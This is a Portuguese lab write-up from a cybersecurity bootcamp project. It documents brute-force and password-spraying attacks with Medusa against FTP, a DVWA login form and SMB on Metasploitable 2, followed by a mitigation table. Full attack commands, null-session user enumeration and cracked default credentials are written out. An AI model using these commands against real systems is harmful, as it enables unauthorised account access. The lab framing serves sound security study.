# 🔐 Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto desenvolvido como parte do Bootcamp de Cybersecurity da **DIO**, com o objetivo de estudar vulnerabilidades relacionadas à autenticação por usuário e senha, utilizando Kali Linux, Medusa, Metasploitable 2 e DVWA.

O laboratório foi preparado em máquinas virtuais no VirtualBox, permitindo estudar conceitos de segurança em um ambiente controlado.

> ⚠️ \*\*Aviso:\*\* este projeto tem finalidade educacional. Qualquer teste de segurança deve ser realizado somente em sistemas próprios ou com autorização explícita. Não utilize técnicas de tentativa automatizada de senhas contra serviços de terceiros.

\---

## 📑 Sumário

* [Objetivo](#-objetivo)
* [Arquitetura do Laboratório](#-arquitetura-do-laboratório)
* [Ferramentas Utilizadas](#-ferramentas-utilizadas)
* [Configuração do Ambiente](#-configuração-do-ambiente)
* [Preparação do DVWA](#-preparação-do-dvwa)
* [Execução dos Cenários](#-execução-dos-cenários)
* [Evidências](#-evidências)
* [Resultados](#-resultados)
* [Medidas de Mitigação](#-medidas-de-mitigação)
* [Aprendizados](#-aprendizados)
* [Referências](#-referências)

\---

## 🎯 Objetivo

Compreender os riscos associados a senhas fracas e à ausência de mecanismos de proteção em sistemas de autenticação.

O projeto aborda conceitos relacionados a:

* Brute force.
* Password spraying.
* Autenticação em serviços FTP, SMB e aplicações web.
* Ferramentas de avaliação de segurança.
* Medidas de prevenção e monitoramento.

O foco da documentação é registrar a preparação do laboratório, executar os três cenários propostos (FTP, DVWA e SMB) e compreender as medidas defensivas correspondentes.

## 🏗️ Arquitetura do Laboratório

O ambiente foi construído utilizando o Oracle VirtualBox.

```mermaid
graph TD
    A\[Computador Windows] --> B\[Oracle VirtualBox]
    B --> C\[Kali Linux]
    B --> D\[Metasploitable 2]
    C <-->|Rede Interna LAB-SECURITY| D
    C --> E\[DVWA instalado localmente]
```

### Endereçamento de rede

|Máquina|Função|Endereço|
|-|-|-|
|Kali Linux|Ambiente de estudo / atacante|192.168.56.10|
|Metasploitable 2|Máquina vulnerável|192.168.56.20|
|DVWA|Aplicação web local|127.0.0.1|

**Rede utilizada:** `LAB-SECURITY`, configurada como **Rede Interna** no VirtualBox (em vez de Host-Only Adapter). Essa escolha isola completamente o tráfego entre as VMs e a internet, mas tem uma particularidade importante: a Rede Interna **não possui servidor DHCP**, diferente do modo Host-Only. Por isso, o endereço IP do Metasploitable precisou ser configurado manualmente (IP estático) em `/etc/network/interfaces`, já que a interface não recebe IP automaticamente nesse modo de rede. Esse problema se repetiu sempre que a VM era reiniciada sem a configuração persistida, e foi corrigido reaplicando o IP estático e validando a conectividade com `ping` antes de cada cenário.

O DVWA foi instalado diretamente no Kali Linux, não sendo necessária uma terceira máquina virtual.

Durante a instalação de pacotes, foi utilizado temporariamente um adaptador NAT para acesso à internet.

## 🛠️ Ferramentas Utilizadas

* **Kali Linux:** distribuição Linux voltada para estudos e avaliações de segurança.
* **Medusa:** ferramenta de auditoria de autenticação utilizada nos três ataques simulados (FTP, web-form e SMB).
* **Nmap:** utilizado para reconhecimento de portas e serviços antes de cada ataque.
* **enum4linux:** utilizado para enumeração de usuários via SMB (sessão nula / RID cycling).
* **Metasploitable 2:** máquina virtual intencionalmente vulnerável.
* **DVWA:** aplicação web vulnerável desenvolvida para fins educacionais.
* **Apache:** servidor web utilizado para disponibilizar o DVWA.
* **PHP:** linguagem utilizada pela aplicação.
* **MariaDB:** sistema de gerenciamento de banco de dados.
* **VirtualBox:** software de virtualização.

## ⚙️ Configuração do Ambiente

### Kali Linux

Foi utilizada uma máquina virtual Kali Linux previamente configurada.

A ferramenta Medusa foi instalada e sua disponibilidade foi verificada no terminal.

### Metasploitable 2

A máquina virtual foi importada e configurada no VirtualBox utilizando seu disco virtual VMDK.

Seu endereço IP identificado foi:

`192.168.56.20`

### Teste de conectividade

A comunicação entre Kali Linux e Metasploitable 2 foi validada por meio de um teste de conectividade.

Durante a preparação do ambiente, a troca do adaptador de rede para **Rede Interna** fez o Metasploitable perder o IP atribuído anteriormente (a interface `eth0` ficou ativa, mas sem endereço IPv4, já que a Rede Interna não oferece DHCP). O problema foi corrigido atribuindo o IP manualmente:

```bash
sudo ifconfig eth0 192.168.56.20 netmask 255.255.255.0 up
```

E posteriormente fixado de forma permanente em `/etc/network/interfaces`:

```
auto eth0
iface eth0 inet static
address 192.168.56.20
netmask 255.255.255.0
```

Resultado do teste de conectividade após a correção:

```
4 packets transmitted, 4 received, 0% packet loss
```

A comunicação entre as máquinas foi confirmada e revalidada antes de cada um dos três cenários de ataque.

## 🌐 Preparação do DVWA

O DVWA foi instalado diretamente no Kali Linux.

Foram preparados os seguintes componentes:

1. Apache.
2. PHP e extensões necessárias.
3. MariaDB.
4. Código-fonte do DVWA.
5. Banco de dados da aplicação.
6. Arquivo de configuração.
7. Permissões necessárias para funcionamento.

O código-fonte foi obtido pelo Git e disponibilizado no diretório `/var/www/html/DVWA`.

O servidor Apache foi testado localmente e retornou HTTP 200, confirmando que estava respondendo às requisições.

### Correções realizadas

Durante a instalação, foram necessários alguns ajustes:

* Correção das permissões dos diretórios de configuração e upload.
* Habilitação do módulo `mod\_rewrite` do Apache.
* Correção da estrutura do arquivo `config.inc.php`.
* Ajuste dos parâmetros de conexão com o MariaDB.
* Inicialização dos serviços Apache e MariaDB.

Após os ajustes, a tela de verificação do DVWA apresentou os requisitos principais como instalados e configurados.

### Primeiro acesso

Foi utilizada a opção **Create / Reset Database** para preparar o banco de dados. O acesso ao painel principal do DVWA foi realizado com as credenciais padrão da aplicação (`admin` / `password`), e o nível de segurança foi ajustado para **Low** antes da execução dos ataques automatizados.

## 🔎 Execução dos Cenários

O desafio propõe o estudo de três situações relacionadas à autenticação. Os três foram executados e validados neste laboratório.

### Cenário 1: FTP

O primeiro cenário aborda os riscos de serviços FTP que utilizam credenciais fracas ou padrões.

**Reconhecimento do serviço:**

```bash
nmap -sV -p 21 192.168.56.20
```

Resultado:

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
```

**Wordlists utilizadas:**

```bash
mkdir -p \~/tcc-medusa/wordlists
echo -e "msfadmin\\nadmin\\nuser\\nroot" > \~/tcc-medusa/wordlists/users.txt
echo -e "123456\\npassword\\nmsfadmin\\ntoor\\nadmin" > \~/tcc-medusa/wordlists/passwords.txt
```

**Execução do ataque:**

```bash
medusa -h 192.168.56.20 \\
       -U \~/tcc-medusa/wordlists/users.txt \\
       -P \~/tcc-medusa/wordlists/passwords.txt \\
       -M ftp -t 4 -f
```

Resultado:

```
ACCOUNT FOUND: \[ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin \[SUCCESS]
```

**Validação manual da credencial encontrada:**

```bash
ftp 192.168.56.20
```

Login realizado com sucesso utilizando as credenciais `msfadmin` / `msfadmin`, confirmando `230 Login successful.`

**Situação:** ataque executado e validado com sucesso. Credencial fraca/padrão identificada no serviço FTP (vsftpd 2.3.4).

### Cenário 2: Autenticação web no DVWA

O segundo cenário automatiza tentativas de login no formulário de Brute Force do DVWA, utilizando o módulo `web-form` do Medusa.

**Preparação:**

* Nível de segurança do DVWA ajustado para **Low**.
* Formulário identificado via código-fonte: método `GET`, campos `username`, `password` e `Login`.
* Cookie de sessão (`PHPSESSID`) e `security=low` capturados via DevTools do navegador.

**Observação técnica:** a sintaxe do módulo `web-form` do Medusa v2.3 instalado neste ambiente difere de exemplos encontrados online. A sintaxe correta foi obtida consultando a ajuda nativa do módulo (`medusa -M web-form -q`), que revelou que o parâmetro `FORM-DATA` usa `?` (não `:`) após o método, e que não existe parâmetro `COOKIE` dedicado — o cookie de sessão deve ser enviado via `CUSTOM-HEADER`.

**Execução do ataque:**

```bash
medusa -h 127.0.0.1 \\
       -U \~/tcc-medusa/wordlists/users.txt \\
       -P \~/tcc-medusa/wordlists/passwords.txt \\
       -M web-form \\
       -m FORM:"/DVWA/vulnerabilities/brute/index.php" \\
       -m FORM-DATA:"GET?username=\&password=\&Login=Login" \\
       -m DENY-SIGNAL:"Username and/or password incorrect" \\
       -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=<sessão capturada>" \\
       -t 4 -f
```

Resultado:

```
ACCOUNT FOUND: \[web-form] Host: 127.0.0.1 User: admin Password: password \[SUCCESS]
```

**Situação:** ataque executado e validado com sucesso. Credencial padrão (`admin`/`password`) identificada no formulário de login do DVWA com nível de segurança Low.

### Cenário 3: SMB e Password Spraying

O terceiro cenário combina enumeração de usuários via SMB (sessão nula) com password spraying utilizando o Medusa.

**Reconhecimento do serviço:**

```bash
nmap -sV -p 139,445 192.168.56.20
```

Resultado:

```
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

**Enumeração de usuários (RID cycling via sessão nula):**

```bash
enum4linux -U 192.168.56.20
```

O Samba do Metasploitable 2 permite **sessões nulas** (sem usuário/senha), o que possibilitou enumerar 34 contas do sistema sem qualquer autenticação prévia — uma vulnerabilidade relevante por si só. Entre as contas identificadas estava `msfadmin`, a mesma conta já comprometida no Cenário 1 (FTP), evidenciando o risco do reuso de credenciais entre serviços.

**Password spraying:**

A partir das contas enumeradas, foi criada uma wordlist com os usuários mais relevantes (`msfadmin`, `user`, `service`, `postgres`, `backup`, `root`, `ftp`), testando um conjunto pequeno de senhas comuns contra todas elas — lógica inversa à do brute force tradicional (muitas senhas contra um usuário), priorizando discrição em vez de volume.

```bash
medusa -h 192.168.56.20 \\
       -U \~/tcc-medusa/wordlists/smb\_users.txt \\
       -P \~/tcc-medusa/wordlists/passwords.txt \\
       -M smbnt -t 2 -f
```

Resultado:

```
ACCOUNT FOUND: \[smbnt] Host: 192.168.56.20 User: msfadmin Password: msfadmin \[SUCCESS (ADMIN$ - Access Allowed)]
```

**Situação:** ataque executado e validado com sucesso. A credencial `msfadmin`/`msfadmin` concedeu acesso administrativo ao compartilhamento `ADMIN$`, confirmando o impacto do reuso da mesma senha fraca em múltiplos serviços (FTP e SMB).

### 🔗 Achado transversal: reuso de credenciais

Um ponto relevante observado ao longo dos três cenários foi que a mesma credencial (`msfadmin` / `msfadmin`) concedeu acesso tanto via **FTP** quanto via **SMB** (com privilégio administrativo no segundo caso). Isso demonstra, na prática, como uma única senha fraca e reutilizada amplia significativamente a superfície de ataque de um sistema.

## 📸 Evidências

As capturas de tela do projeto ficam armazenadas no diretório `images/`.

|Arquivo|Descrição|
|-|-|
|`01\_recon.png`|Reconhecimento inicial com nmap|
|`02\_ftp\_medusa\_sucesso.png`|Medusa encontrando a credencial válida no serviço FTP|
|`02\_ftp\_validacao\_manual.png`|Login manual validando a credencial encontrada no FTP|
|`03\_dvwa\_brute\_force\_interface.png`|Interface do módulo Brute Force do DVWA|
|`03\_dvwa\_medusa\_sucesso.png`|Medusa encontrando a credencial válida no formulário web do DVWA|
|`04\_smb\_enum\_usuarios.png`|Enumeração de usuários via enum4linux|
|`04\_smb\_medusa\_sucesso.png`|Medusa encontrando a credencial válida via SMB (password spraying)|

## 📊 Resultados

|Cenário|Serviço|Usuário encontrado|Senha encontrada|Observação|
|-|-|-|-|-|
|1|FTP (vsftpd 2.3.4)|msfadmin|msfadmin|Validado manualmente via `ftp`|
|2|DVWA Login (web-form)|admin|password|Nível de segurança: Low|
|3|SMB (smbnt)|msfadmin|msfadmin|Acesso administrativo (`ADMIN$`)|

|Atividade|Resultado|
|-|-|
|Preparação do Kali Linux|Concluída|
|Instalação da Medusa|Concluída|
|Configuração do Metasploitable 2|Concluída|
|Comunicação entre as máquinas|Confirmada (corrigida após troca de adaptador de rede)|
|Instalação do Apache, PHP e MariaDB|Concluída|
|Instalação do DVWA|Concluída|
|Criação do banco de dados|Concluída|
|Acesso ao DVWA|Confirmado|
|**Ataque FTP (Medusa)**|**Credencial encontrada: `msfadmin` / `msfadmin`**|
|**Ataque DVWA (Medusa)**|**Credencial encontrada: `admin` / `password`**|
|**Ataque SMB / Password Spraying (Medusa)**|**Credencial encontrada: `msfadmin` / `msfadmin` (acesso ADMIN$)**|

## 🛡️ Medidas de Mitigação

|Risco|Medida de proteção|
|-|-|
|Senhas fracas|Exigir senhas fortes e exclusivas|
|Reuso de credenciais entre serviços|Adotar senhas únicas por sistema e gerenciador de senhas|
|Tentativas repetidas de login|Aplicar limitação de tentativas (account lockout)|
|Ausência de autenticação adicional|Implementar MFA|
|Serviços sem criptografia|Utilizar protocolos seguros (ex: SFTP em vez de FTP)|
|Falta de monitoramento|Registrar e analisar eventos de autenticação|
|Sessões nulas em SMB (enumeração sem autenticação)|Desabilitar sessões nulas e restringir RID cycling|
|Exposição de serviços SMB|Restringir acessos e permissões, segmentar rede|
|Tentativas automatizadas|Implementar mecanismos de detecção e bloqueio (ex: Fail2ban)|

## 📚 Aprendizados

Durante a execução deste laboratório, foram estudados e praticados:

* Configuração de máquinas virtuais no VirtualBox.
* Criação de uma rede interna para comunicação entre máquinas.
* Diferença prática entre Rede Interna e Host-Only Adapter (presença ou ausência de DHCP).
* Diagnóstico de problemas de conectividade entre VMs (IP estático vs. dinâmico).
* Instalação e configuração do DVWA (Apache, PHP, MariaDB).
* Execução de ataque de força bruta real contra serviço FTP com Medusa.
* Automação de tentativas de login em formulário web (DVWA) com o módulo `web-form`, incluindo a leitura da sintaxe correta diretamente na ajuda da ferramenta.
* Enumeração de usuários via SMB utilizando sessão nula (RID cycling) com enum4linux.
* Diferença conceitual e prática entre brute force (muitas senhas, um usuário) e password spraying (poucas senhas, muitos usuários).
* Validação manual de credenciais encontradas por ferramentas automatizadas, antes de considerá-las como achado confirmado.
* Identificação do risco de reuso de credenciais entre diferentes serviços de um mesmo sistema.
* Medidas de proteção contra tentativas indevidas de acesso.

## 🔗 Referências

* [Kali Linux](https://www.kali.org/)
* [Medusa](https://github.com/jmk-foofus/medusa)
* [DVWA](https://github.com/digininja/DVWA)
* [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/)
* [Oracle VirtualBox](https://www.virtualbox.org/)
* [Nmap](https://nmap.org/book/man.html)

\---

## 👤 Autor

**Dante da Silva Andrade Sampaio**

Projeto desenvolvido como parte do Bootcamp de Cybersecurity da **DIO**, com base no desafio:

*Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux.*

[GitHub](https://github.com/dsndrade) 

  \*\*Observação\*\*



Neste projeto foi utilizado a Inteligência Artificial "Claude Code" a fim de retirar dúvidas, resumir textos, tirar dúvidas sobre comandos e compreender melhor a proposta, sendo meu Copiloto do projeto, o qual aprendemos no primeiro módulo sobre Engenharia de prompt. 

